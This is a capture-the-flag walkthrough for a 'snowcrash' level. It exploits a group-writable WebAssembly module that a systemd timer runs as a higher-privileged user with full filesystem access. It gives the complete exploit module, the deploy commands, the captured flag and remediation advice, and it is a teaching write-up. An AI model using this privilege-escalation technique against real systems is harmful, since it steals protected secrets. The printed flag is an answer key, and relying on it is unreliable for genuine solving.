## 1. Recon: user and groups

```bash
level05@snowcrsash:~$ id
uid=1006(level05) gid=1008(level05) groups=1008(level05),986(metaverse),1001(levelgroup)
```

`level05` is a member of an unusual group, **`metaverse`**. That is the thread to pull on, so we enumerate everything owned by, or grouped under, `flag05` and `metaverse`.

```bash
level05@snowcrash:~$ find / -user flag05 -o -group flag05 -o -group metaverse 2>/dev/null
/home/flag05                              # no access
/opt/snowcrash/level05
/opt/snowcrash/level05/metaverse.wasm
```

The interesting hit is `/opt/snowcrash/level05/metaverse.wasm`. We inspect that directory.

```bash
level05@snowcrash:/opt/snowcrash/level05$ ls -l
total 8
-rw-rw-r-- 1 root metaverse 286 Jun  9  2026 metaverse.wasm
-rw-r--r-- 1 root root      855 Jun  9  2026 metaverse.wat
```

Two observations:

- `metaverse.wasm` is **owned by root, group `metaverse`, mode `rw-rw-r--`** — the group has **write** permission, and we are in that group. We can overwrite it.
- `metaverse.wat` is the human-readable source of the module (read-only). There is **no runner, no SUID binary, and no execute bit here** — so something _elsewhere_ executes the `.wasm`.

---

## 2. Reading the source

```bash
level05@snowcrash:/opt/snowcrash/level05$ cat metaverse.wat
(module
  (import "wasi_snapshot_preview1" "fd_write"  (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit" (func $proc_exit (param i32)))
  (memory (export "memory") 1)
  (data (i32.const 0) "Metaverse online. Signal integrity: 91%\n")
  (func $compute_integrity (export "compute_integrity") (result i32) i32.const 91)
  (func $validate_signal   (export "validate_signal") (param i32) (result i32)
    local.get 0 i32.const 0 i32.gt_s if (result i32) i32.const 1 else i32.const 0 end)
  (func $_start (export "_start")
    i32.const 64 i32.const 0  i32.store      ;; iovec.buf  = 0  (string address)
    i32.const 68 i32.const 41 i32.store      ;; iovec.len  = 41
    i32.const 1 i32.const 64 i32.const 1 i32.const 72 call $fd_write drop  ;; write to stdout
    i32.const 0 call $proc_exit))
```

The module is harmless on its own: `_start` just prints the banner `Metaverse online. Signal integrity: 91%` to stdout via the WASI `fd_write` call, then exits. The exported `compute_integrity` / `validate_signal` functions are never called by `_start`. There is no input to `_start` and no memory-safety bug to abuse — so the vulnerability is not _in_ the module. It is in **who runs it, and with what privileges**.

---

## 3. Execution mechanism: systemd service + timer

We look for a systemd unit tied to flag05.

```bash
level05@snowcrash:/opt/snowcrash/level05$ for u in $(systemctl list-units --type=service,timer --all --no-legend --plain | awk '{print $1}'); do \
  s=$u; [[ $u == *.timer ]] && s=$(systemctl show "$u" -p Unit --value); \
  usr=$(systemctl show "$s" -p User --value); echo "${usr:-root} $u $s"; done | sort | column -t | grep flag05
flag05   metaverse.service   metaverse.service
flag05   metaverse.timer     metaverse.service
```

Both a service and a timer run as **flag05**. We read them.

```bash
level05@snowcrash:/opt/snowcrash/level05$ systemctl cat metaverse.service
# /etc/systemd/system/metaverse.service
[Unit]
Description=Metaverse WASM runtime (one-shot)
After=network.target

[Service]
Type=oneshot
User=flag05
ExecStart=/usr/local/bin/wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm
StandardOutput=journal
StandardError=journal
```

```bash
level05@snowcrash:/opt/snowcrash/level05$ systemctl cat metaverse.timer
# /etc/systemd/system/metaverse.timer
[Unit]
Description=Metaverse WASM runtime — runs every 30 seconds
Requires=metaverse.service

[Timer]
OnBootSec=15s
OnUnitActiveSec=30s
AccuracySec=1s

[Install]
WantedBy=timers.target
```

So every **30 seconds**, `metaverse.service` executes:

```
/usr/local/bin/wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm
```

as **flag05**. The `--dir=/` flag is the critical detail: it **preopens the entire root filesystem** and hands it to the module, so the WASM can read and write anything flag05 can.

---

## 4. The vulnerability

Three conditions line up into a privilege escalation:

1. **We control the code.** `metaverse.wasm` is group-writable by `metaverse`, and `level05` is in that group.
2. **It runs as a higher-privileged user.** The service executes it as **flag05**, automatically, every 30 seconds.
3. **The sandbox is wide open.** `wasmtime --dir=/` gives the module full filesystem access under flag05's identity.

WASM is normally sandboxed and can only touch what the runtime grants it. Here the runtime grants everything. So replacing the module lets us run arbitrary file I/O as flag05 — including reading `/home/flag05/.flag`, which we cannot read directly.

---

## 5. Tooling check

```bash
level05@snowcrash:/opt/snowcrash/level05$ which wat2wasm wasm2wat wasmtime
/usr/local/bin/wat2wasm
/usr/local/bin/wasm2wat
/usr/local/bin/wasmtime
level05@snowcrash:/opt/snowcrash/level05$ wasmtime --version
wasmtime-cli 16.0.0
```

`wat2wasm` lets us compile our own module from source.

---

## 6. Building the exploit module

The plan: write a module that (1) opens `/home/flag05/.flag` for reading, (2) reads it into memory, (3) creates `/tmp/flag05.txt`, and (4) writes the contents there — a file `level05` can read.

Two WASI details drive the design:

- **Paths must be relative.** With `--dir=/`, the preopened root is the module's directory file descriptor **fd 3** (fds 0/1/2 are stdin/stdout/stderr, so the first preopen is 3). `wasmtime` rejects absolute paths, so we use `home/flag05/.flag`, which resolves against fd 3 to `/home/flag05/.flag`.
- **Request only the rights you need.** `path_open`'s rights mask must match the file: the flag is read-only, so we ask for `FD_READ` (`2`) only — requesting write on it would fail with `EACCES`. The output file is opened with `FD_WRITE` (`64`) plus `oflags = 9` (`O_CREAT | O_TRUNC`) to create and blank it.

```bash
level05@snowcrash:/opt/snowcrash/level05$ cat > /tmp/exploit.wat << 'WAT_EOF'
(module
  (import "wasi_snapshot_preview1" "path_open"
    (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read"
    (func $fd_read  (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit"
    (func $proc_exit (param i32)))

  (memory (export "memory") 1)

  (data (i32.const 0)   "home/flag05/.flag")   ;; source path  (relative to fd 3 = "/")
  (data (i32.const 400) "tmp/flag05.txt")   ;; output path

  (func $_start (export "_start")
    (local $fd1 i32) (local $fd2 i32) (local $nread i32)

    ;; open source for reading: path_open(3,0, ptr=0,len=17, oflags=0, rights=FD_READ(2),0,0, ret=80)
    i32.const 3 i32.const 0 i32.const 0 i32.const 17 i32.const 0
    i64.const 2 i64.const 0 i32.const 0 i32.const 80
    call $path_open drop
    i32.const 80 i32.load local.set $fd1

    ;; iovec at 64 = { buf=2000, len=100 }
    i32.const 64 i32.const 2000 i32.store
    i32.const 68 i32.const 100  i32.store

    ;; read into memory, bytes-read stored at 88
    local.get $fd1 i32.const 64 i32.const 1 i32.const 88 call $fd_read drop
    i32.const 88 i32.load local.set $nread

    ;; create+truncate output for writing: oflags=9 (CREAT|TRUNC), rights=FD_WRITE(64), ret=500
    i32.const 3 i32.const 0 i32.const 400 i32.const 14 i32.const 9
    i64.const 64 i64.const 0 i32.const 0 i32.const 500
    call $path_open drop
    i32.const 500 i32.load local.set $fd2

    ;; iovec at 64 = { buf=2000, len=nread }
    i32.const 64 i32.const 2000 i32.store
    i32.const 68 local.get $nread i32.store

    ;; write the flag bytes into the output file
    local.get $fd2 i32.const 64 i32.const 1 i32.const 88 call $fd_write drop

    i32.const 0 call $proc_exit))
WAT_EOF
```

---

## 7. Compile, back up, deploy

```bash
level05@snowcrash:/opt/snowcrash/level05$ wat2wasm /tmp/exploit.wat -o /tmp/exploit.wasm

level05@snowcrash:/opt/snowcrash/level05$ cp /opt/snowcrash/level05/metaverse.wasm /tmp/metaverse.wasm.orig   # keep original

level05@snowcrash:/opt/snowcrash/level05$ cp /tmp/exploit.wasm /opt/snowcrash/level05/metaverse.wasm        # swap in ours
```

The copy succeeds because the `metaverse` group has write permission on the file.

---

## 8. Trigger and capture

The timer fires every 30 seconds, so we wait one cycle and read the output flag05 produced for us.

```bash
level05@snowcrash:/opt/snowcrash/level05$ sleep 35

level05@snowcrash:/opt/snowcrash/level05$ cat /tmp/flag05.txt
viuaaale9huek52boumoomioc
```

The flag was written by flag05's own process — it read its protected `.flag` and copied it to `/tmp` on our behalf.

**Flag: `viuaaale9huek52boumoomioc`**

(Tidy up by restoring the original module: `cp /tmp/metaverse.wasm.orig /opt/snowcrash/level05/metaverse.wasm`.)

---

## 9. Root cause and remediation

The failure is a privileged process executing lower-privilege-writable code inside an over-permissive sandbox. Fixes, any one of which breaks the chain:

- **Do not let a lower-privilege group write code that a privileged user executes** — `metaverse.wasm` should not be group-writable by `metaverse`.
- **Scope the sandbox.** Replace `--dir=/` with the minimum directory the module actually needs; never preopen the whole filesystem.
- **Run the module as an unprivileged, isolated user** with no access to other levels' secrets.